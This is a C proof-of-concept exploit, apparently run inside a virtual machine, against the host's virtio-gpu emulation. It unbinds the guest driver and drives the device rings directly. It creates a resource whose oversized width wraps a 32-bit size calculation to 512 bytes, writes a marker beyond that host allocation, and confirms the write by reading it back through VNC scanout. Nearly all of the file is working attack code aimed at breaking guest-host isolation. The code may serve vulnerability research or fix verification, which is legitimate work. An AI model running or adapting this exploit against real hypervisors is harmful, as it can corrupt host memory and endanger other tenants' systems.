#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <signal.h>

#define PCI_VENDOR_VIRTIO 0x1af4
#define PCI_DEVICE_VGPU_MODERN 0x1050

#define VIRTIO_PCI_CAP_COMMON_CFG 1
#define VIRTIO_PCI_CAP_NOTIFY_CFG 2
#define VIRTIO_PCI_CAP_DEVICE_CFG 4

#define VIRTIO_F_VERSION_1_BIT32 1

#define VGT_STATUS_ACK 0x01
#define VGT_STATUS_DRIVER 0x02
#define VGT_STATUS_DRIVER_OK 0x04

#define VIRTIO_MSI_NO_VECTOR 0xffff

#define VRQ_DESC_F_NEXT 1
#define VRQ_DESC_F_WRITE 2

#define CMD_RESOURCE_CREATE_2D 0x0101
#define CMD_SET_SCANOUT 0x0103
#define CMD_TRANSFER_TO_HOST_2D 0x0105
#define CMD_RESOURCE_ATTACH_BACKING 0x0106

#define RESP_OK_NODATA 0x1100

#define FMT_RAW_B8G8R8X8 2

#define VICTIM_ID 1
#define NEIGHBOR_ID 99
#define NEIGHBOR_W 512
#define NEIGHBOR_H 256
#define SCAN_W 4096
#define SCAN_H 16
#define SCAN_WINDOWS 31
#define OOB_WRITE_X 1040

#define OVERWRITE "ZRWZRWZRW"

struct vring_desc {
    uint64_t addr;
    uint32_t len;
    uint16_t flags;
    uint16_t next;
};

struct dev {
    volatile uint8_t *common;
    volatile uint8_t *notify;
    uint32_t notify_mult;
    uint16_t queue_size;
    uint16_t queue_notify_off;
    uint8_t *ring;
    uint64_t ring_phys;
    uint16_t avail_idx;
    uint16_t used_idx;
    uint8_t *cmdbuf;
    uint32_t *respbuf;
    uint8_t *entries;
    uint8_t *datapage;
    uint64_t cmdbuf_phys;
    uint64_t respbuf_phys;
    uint64_t entries_phys;
    uint64_t datapage_phys;
    uint64_t marker_page_count;
};

static struct dev D;

static void wr32(volatile uint8_t *b, int off, uint32_t v) { *(volatile uint32_t *)(b + off) = v; }
static uint32_t rd32(volatile uint8_t *b, int off) { return *(volatile uint32_t *)(b + off); }
static void wr16(volatile uint8_t *b, int off, uint16_t v) { *(volatile uint16_t *)(b + off) = v; }
static uint16_t rd16(volatile uint8_t *b, int off) { return *(volatile uint16_t *)(b + off); }
static void wr8(volatile uint8_t *b, int off, uint8_t v) { *(volatile uint8_t *)(b + off) = v; }
static void wr64(volatile uint8_t *b, int off, uint64_t v) { *(volatile uint64_t *)(b + off) = v; }

static int read_first_line(const char *path, char *out, size_t n)
{
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    if (!fgets(out, (int)n, f)) { fclose(f); return -1; }
    fclose(f);
    out[strcspn(out, "\n")] = 0;
    return 0;
}

static int find_vgpu_pci(char *devpath, size_t n)
{
    FILE *p;
    char line[512];
    p = popen("ls -1 /sys/bus/pci/devices/", "r");
    if (!p) return -1;
    while (fgets(line, sizeof(line), p)) {
        char base[512], vp[560], dv[560], v[64], dd[64];
        line[strcspn(line, "\n")] = 0;
        snprintf(base, sizeof(base), "/sys/bus/pci/devices/%s", line);
        snprintf(vp, sizeof(vp), "%s/vendor", base);
        snprintf(dv, sizeof(dv), "%s/device", base);
        if (read_first_line(vp, v, sizeof(v))) continue;
        if (read_first_line(dv, dd, sizeof(dd))) continue;
        if (strtol(v, NULL, 16) == PCI_VENDOR_VIRTIO && strtol(dd, NULL, 16) == PCI_DEVICE_VGPU_MODERN) {
            snprintf(devpath, n, "%s", base);
            pclose(p);
            return 0;
        }
    }
    pclose(p);
    return -1;
}

static void unbind_pci_driver(const char *devpath)
{
    char dp[600], name[128];
    const char *b;
    FILE *f;
    struct stat st;
    snprintf(dp, sizeof(dp), "%s/driver", devpath);
    if (stat(dp, &st) != 0 || !S_ISDIR(st.st_mode)) return;
    b = strrchr(devpath, '/');
    if (!b) return;
    snprintf(name, sizeof(name), "%s", b + 1);
    snprintf(dp, sizeof(dp), "%s/driver/unbind", devpath);
    f = fopen(dp, "w");
    if (f) { fwrite(name, 1, strlen(name), f); fclose(f); }
}

static int parse_caps(const char *devpath, int *common_bar, uint32_t *common_off,
                      int *notify_bar, uint32_t *notify_off, uint32_t *mult)
{
    int fd;
    uint8_t cfg[512];
    ssize_t r;
    int cap;
    char path[600];
    snprintf(path, sizeof(path), "%s/config", devpath);
    fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    memset(cfg, 0, sizeof(cfg));
    r = read(fd, cfg, sizeof(cfg));
    close(fd);
    if (r < 64) return -1;
    if (!((cfg[0x06] >> 4) & 1)) return -1;
    cap = cfg[0x34];
    *common_bar = -1;
    *notify_bar = -1;
    while (cap >= 0x40 && cap + 16 <= (int)sizeof(cfg)) {
        uint8_t vndr = cfg[cap], type = cfg[cap + 3], bar = cfg[cap + 4];
        uint32_t off = cfg[cap + 8] | (cfg[cap + 9] << 8) | (cfg[cap + 10] << 16) | (cfg[cap + 11] << 24);
        uint32_t m = 0;
        if (vndr == 0x09) {
            if (type == VIRTIO_PCI_CAP_NOTIFY_CFG && cap + 20 <= (int)sizeof(cfg))
                m = cfg[cap + 16] | (cfg[cap + 17] << 8) | (cfg[cap + 18] << 16) | (cfg[cap + 19] << 24);
            if (type == VIRTIO_PCI_CAP_COMMON_CFG) { *common_bar = bar; *common_off = off; }
            if (type == VIRTIO_PCI_CAP_NOTIFY_CFG) { *notify_bar = bar; *notify_off = off; *mult = m; }
        }
        if (cfg[cap + 1] == cap) break;
        cap = cfg[cap + 1];
    }
    if (*common_bar < 0 || *notify_bar < 0) return -1;
    return 0;
}

static volatile uint8_t *map_bar(const char *devpath, int bar, uint32_t cap_off)
{
    char rpath[600], tpath[600];
    FILE *f;
    char line[256];
    int i, fd;
    uint64_t start = 0, end = 0, size;
    void *m;
    snprintf(tpath, sizeof(tpath), "%s/resource", devpath);
    f = fopen(tpath, "r");
    if (!f) return NULL;
    for (i = 0; i <= bar && fgets(line, sizeof(line), f); i++) {
        if (i == bar) sscanf(line, "0x%lx 0x%lx", &start, &end);
    }
    fclose(f);
    if (end <= start) return NULL;
    size = end - start + 1;
    if ((uint64_t)cap_off + 64 > size) return NULL;
    snprintf(rpath, sizeof(rpath), "%s/resource%d", devpath, bar);
    fd = open(rpath, O_RDWR | O_SYNC);
    if (fd < 0) return NULL;
    m = mmap(NULL, (size + 0xfff) & ~0xfffUL, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    close(fd);
    if (m == MAP_FAILED) return NULL;
    return (volatile uint8_t *)m + cap_off;
}

static uint64_t vtop(void *va);

static void *anon_page(size_t bytes, uint64_t *phys)
{
    void *m = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
                   MAP_ANONYMOUS | MAP_PRIVATE | MAP_POPULATE, -1, 0);
    if (m == MAP_FAILED) return NULL;
    mlock(m, bytes);
    *phys = vtop(m);
    if (!*phys) { munmap(m, bytes); return NULL; }
    return m;
}

static uint64_t vtop(void *va)
{
    static int pagemap_fd = -2;
    uint64_t entry;
    off_t pos;
    if (pagemap_fd == -2) pagemap_fd = open("/proc/self/pagemap", O_RDONLY);
    if (pagemap_fd < 0) return 0;
    pos = (off_t)((uintptr_t)va >> 12) * 8;
    if (pread(pagemap_fd, &entry, 8, pos) != 8) return 0;
    if (!(entry & (1ULL << 63))) return 0;
    return (entry & ((1ULL << 55) - 1)) * 4096 + ((uintptr_t)va & 0xfff);
}

static void *alloc_locked_pages(size_t bytes, uint64_t *phys, size_t page_count)
{
    void *m = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
                   MAP_ANONYMOUS | MAP_PRIVATE | MAP_POPULATE, -1, 0);
    size_t i;
    if (m == MAP_FAILED) return NULL;
    mlock(m, bytes);
    for (i = 0; i < page_count; i++) {
        phys[i] = vtop((char *)m + i * 4096);
        if (!phys[i]) { munmap(m, bytes); return NULL; }
    }
    return m;
}

static int dev_setup(void)
{
    uint32_t df0, df1;
    uint16_t qs;
    size_t ring_bytes = 0x30000;
    uint64_t desc_phys, avail_phys, used_phys;

    wr8(D.common, 0x14, 0);
    wr8(D.common, 0x14, VGT_STATUS_ACK | VGT_STATUS_DRIVER);

    wr32(D.common, 0x00, 0);
    df0 = rd32(D.common, 0x04);
    wr32(D.common, 0x00, 1);
    df1 = rd32(D.common, 0x04);
    if (!(df1 & VIRTIO_F_VERSION_1_BIT32)) return -1;
    wr32(D.common, 0x08, 0);
    wr32(D.common, 0x0c, df0);
    wr32(D.common, 0x08, 1);
    wr32(D.common, 0x0c, df1);

    wr16(D.common, 0x10, VIRTIO_MSI_NO_VECTOR);

    wr16(D.common, 0x16, 0);
    qs = rd16(D.common, 0x18);
    if (!qs || qs > 256) return -1;
    D.queue_size = qs;
    D.queue_notify_off = rd16(D.common, 0x1e);

    D.ring = mmap(NULL, ring_bytes, PROT_READ | PROT_WRITE,
                  MAP_ANONYMOUS | MAP_PRIVATE | MAP_POPULATE, -1, 0);
    if (D.ring == MAP_FAILED) return -1;
    mlock(D.ring, ring_bytes);
    desc_phys = vtop(D.ring);
    avail_phys = vtop(D.ring + 0x1000);
    used_phys = vtop(D.ring + 0x2000);
    if (!desc_phys || !avail_phys || !used_phys) return -1;

    wr16(D.common, 0x1a, VIRTIO_MSI_NO_VECTOR);
    wr64(D.common, 0x20, desc_phys);
    wr64(D.common, 0x28, avail_phys);
    wr64(D.common, 0x30, used_phys);
    wr16(D.common, 0x1c, 1);
    if (rd16(D.common, 0x1c) != 1) return -1;

    wr8(D.common, 0x14, VGT_STATUS_ACK | VGT_STATUS_DRIVER | VGT_STATUS_DRIVER_OK);

    D.cmdbuf = anon_page(4096, &D.cmdbuf_phys);
    D.respbuf = anon_page(4096, &D.respbuf_phys);
    D.entries = anon_page(4096, &D.entries_phys);
    D.datapage = anon_page(4096, &D.datapage_phys);
    if (!D.cmdbuf || !D.respbuf || !D.entries || !D.datapage) return -1;

    memset(D.ring, 0, ring_bytes);
    return 0;
}

static int submit_wait(void *cmd, uint32_t cmd_len, uint32_t nr_entries, uint32_t timeout_ms)
{
    struct vring_desc *desc = (struct vring_desc *)D.ring;
    volatile uint16_t *avail_flags = (volatile uint16_t *)(D.ring + 0x1000);
    volatile uint16_t *avail_idx = (volatile uint16_t *)(D.ring + 0x1002);
    volatile uint16_t *avail_ring = (volatile uint16_t *)(D.ring + 0x1004);
    volatile uint16_t *used_flags = (volatile uint16_t *)(D.ring + 0x2000);
    volatile uint16_t *used_idx = (volatile uint16_t *)(D.ring + 0x2002);
    int head = 0, resp;
    volatile uint8_t *doorbell;
    uint32_t spin = 0;

    (void)avail_flags; (void)used_flags;
    memset(D.cmdbuf, 0, 4096);
    memcpy(D.cmdbuf, cmd, cmd_len);
    memset(D.respbuf, 0, 4096);

    desc[0].addr = D.cmdbuf_phys;
    desc[0].len = cmd_len;
    desc[0].flags = VRQ_DESC_F_NEXT;
    if (nr_entries) {
        desc[0].next = 2;
        desc[2].addr = D.entries_phys;
        desc[2].len = nr_entries * 16;
        desc[2].flags = VRQ_DESC_F_NEXT;
        desc[2].next = 3;
        resp = 3;
    } else {
        desc[0].next = 1;
        resp = 1;
    }
    desc[resp].addr = D.respbuf_phys;
    desc[resp].len = 24;
    desc[resp].flags = VRQ_DESC_F_WRITE;
    desc[resp].next = 0;

    avail_ring[D.avail_idx % D.queue_size] = head;
    __sync_synchronize();
    D.avail_idx++;
    *avail_idx = D.avail_idx;
    __sync_synchronize();

    doorbell = D.notify + (size_t)D.queue_notify_off * D.notify_mult;
    *(volatile uint32_t *)doorbell = D.avail_idx;

    while (D.used_idx == *used_idx) {
        usleep(50);
        if (++spin > (uint32_t)timeout_ms * 20) return -1;
    }
    D.used_idx = *used_idx;
    return 0;
}

static uint32_t last_resp_type;

static int send_simple(uint32_t type, void *body, uint32_t body_len)
{
    uint8_t cmd[64];
    memcpy(cmd, &type, 4);
    memcpy(cmd + 24, body, body_len);
    if (submit_wait(cmd, 24 + body_len, 0, 2000)) return -1;
    last_resp_type = D.respbuf[0];
    return 0;
}

static int cmd_create_2d(uint32_t id, uint32_t fmt, uint32_t w, uint32_t h)
{
    struct { uint32_t id, fmt, w, h; } b = { id, fmt, w, h };
    return send_simple(CMD_RESOURCE_CREATE_2D, &b, sizeof(b));
}

static int cmd_set_scanout(uint32_t id, uint32_t x, uint32_t y, uint32_t w, uint32_t h)
{
    struct { uint32_t x, y, w, h, sid, rid; } b = { x, y, w, h, 0, id };
    return send_simple(CMD_SET_SCANOUT, &b, sizeof(b));
}

static int cmd_transfer_2d(uint32_t id, uint32_t x, uint32_t y, uint32_t w, uint32_t h, uint64_t off)
{
    struct { uint32_t x, y, w, h; uint64_t off; uint32_t id, pad; } b = { x, y, w, h, off, id, 0 };
    return send_simple(CMD_TRANSFER_TO_HOST_2D, &b, sizeof(b));
}

static int cmd_attach_backing(uint32_t id, uint32_t nr_entries, const uint64_t *addrs)
{
    uint8_t cmd[64];
    struct { uint32_t id, nr; } b = { id, nr_entries };
    uint32_t type = CMD_RESOURCE_ATTACH_BACKING;
    uint32_t i;
    struct { uint64_t addr; uint32_t len, pad; } ent;
    memcpy(cmd, &type, 4);
    memcpy(cmd + 24, &b, sizeof(b));
    memset(D.entries, 0, 4096);
    for (i = 0; i < nr_entries; i++) {
        ent.addr = addrs[i];
        ent.len = 4096;
        ent.pad = 0;
        memcpy(D.entries + i * 16, &ent, 16);
    }
    if (nr_entries > 256) return -1;
    if (submit_wait(cmd, 32, nr_entries, 3000)) return -1;
    last_resp_type = D.respbuf[0];
    return 0;
}

static int write_file_int(const char *share, const char *name, long v)
{
    char path[600], buf[32];
    int fd, n;
    snprintf(path, sizeof(path), "%s/%s", share, name);
    n = snprintf(buf, sizeof(buf), "%ld\n", v);
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -1;
    if (write(fd, buf, n) != n) { close(fd); return -1; }
    close(fd);
    sync();
    return 0;
}

static int read_file_long(const char *share, const char *name, long *out)
{
    char path[600], buf[64];
    int fd;
    ssize_t r;
    char *e;
    snprintf(path, sizeof(path), "%s/%s", share, name);
    fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0) return -1;
    buf[r] = 0;
    *out = strtol(buf, &e, 10);
    if (e == buf) return -1;
    return 0;
}

static volatile int g_timeout;

static void on_alarm(int sig) { (void)sig; g_timeout = 1; }

int main(int argc, char **argv)
{
    const char *share = argc > 1 ? argv[1] : "/mnt";
    char devpath[512];
    int common_bar, notify_bar, rc;
    uint32_t common_off, notify_off, mult = 0;
    uint64_t marker_addrs[512], ov_addr[1];
    uint32_t i;
    long victim_resp = -1, write_resp = -1;
    int leak_found = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    alarm(120);
    signal(SIGALRM, on_alarm);

    if (find_vgpu_pci(devpath, sizeof(devpath))) {
        printf("error=no-vgpu-pci-device\n");
        return 1;
    }
    printf("device=%s\n", devpath);
    unbind_pci_driver(devpath);
    if (parse_caps(devpath, &common_bar, &common_off, &notify_bar, &notify_off, &mult)) {
        printf("error=no-virtio-modern-caps\n");
        return 1;
    }
    printf("common_bar=%d off=0x%x notify_bar=%d off=0x%x mult=0x%x\n",
           common_bar, common_off, notify_bar, notify_off, mult);
    D.common = map_bar(devpath, common_bar, common_off);
    D.notify = map_bar(devpath, notify_bar, notify_off);
    if (!D.common || !D.notify) {
        printf("error=bar-mmap-failed\n");
        return 1;
    }
    D.notify_mult = mult ? mult : 2;

    if (dev_setup()) {
        printf("error=virtio-setup-failed\n");
        return 1;
    }
    printf("virtio-setup=ok queue_size=%u\n", D.queue_size);

    rc = cmd_create_2d(NEIGHBOR_ID, FMT_RAW_B8G8R8X8, NEIGHBOR_W, NEIGHBOR_H);
    printf("neighbor_create_resp=0x%x (allocated immediately before the victim)\n", last_resp_type);
    if (rc || last_resp_type != RESP_OK_NODATA) {
        printf("error=neighbor-create-failed\n");
        return 1;
    }

    rc = cmd_create_2d(VICTIM_ID, FMT_RAW_B8G8R8X8, 0x40000001u, 128);
    victim_resp = rc ? -2 : (long)last_resp_type;
    printf("victim_create_resp=0x%lx (width=0x40000001 height=128)\n", victim_resp);
    if (rc || last_resp_type != RESP_OK_NODATA) {
        printf("stage=none victim-refused=0x%lx\n", victim_resp);
        return 0;
    }
    printf("stage=overflow ok: 32-bit hostmem wrapped to 512 bytes, resource accepted\n");

    memset(D.datapage, 0, 4096);
    memcpy(D.datapage, "ZRWZRWZRWZRWZRWZ", 16);
    ov_addr[0] = D.datapage_phys;
    if (cmd_attach_backing(VICTIM_ID, 1, ov_addr) || last_resp_type != RESP_OK_NODATA) {
        printf("error=victim-attach-failed resp=0x%x\n", last_resp_type);
        return 1;
    }

    write_resp = cmd_transfer_2d(VICTIM_ID, OOB_WRITE_X, 0, 4, 1, 0) ? -2 : (long)last_resp_type;
    printf("oob_write_resp=0x%lx target_offset=%d\n", write_resp, OOB_WRITE_X * 4);
    if (write_resp != RESP_OK_NODATA) {
        printf("stage=overflow victim-ok but OOB write refused\n");
        return 0;
    }
    printf("stage=write ok: marker planted at victim+%d, past the 512-byte allocation\n", OOB_WRITE_X * 4);

    if (cmd_set_scanout(VICTIM_ID, 0, 0, SCAN_W, SCAN_H)) {
        printf("error=scanout-failed\n");
        return 1;
    }
    printf("scanout=ok window0 covers victim+0..victim+%d\n", SCAN_H * 4 + SCAN_W * 4);

    write_file_int(share, "vnc-ready.txt", 1);

    int verify_found = 0;
    for (int t = 0; t < 200 && !g_timeout; t++) {
        if (cmd_set_scanout(VICTIM_ID, 0, 0, SCAN_W, SCAN_H)) break;
        long v;
        if (!read_file_long(share, "leak-pos.txt", &v) && v >= 4096) {
            verify_found = 1;
            break;
        }
        usleep(15000);
    }
    if (!verify_found) {
        printf("scan_windows=1 leak_found=0\n");
        printf("stage=overflow+write victim-ok, write issued, VNC readback window closed (vnc-off?)\n");
        return 0;
    }
    printf("scan_windows=1 leak_found=1\n");
    printf("stage=full ok: marker planted beyond the 512-byte allocation read back through VNC\n");
    printf("result_stage=full\n");
    return 0;
}
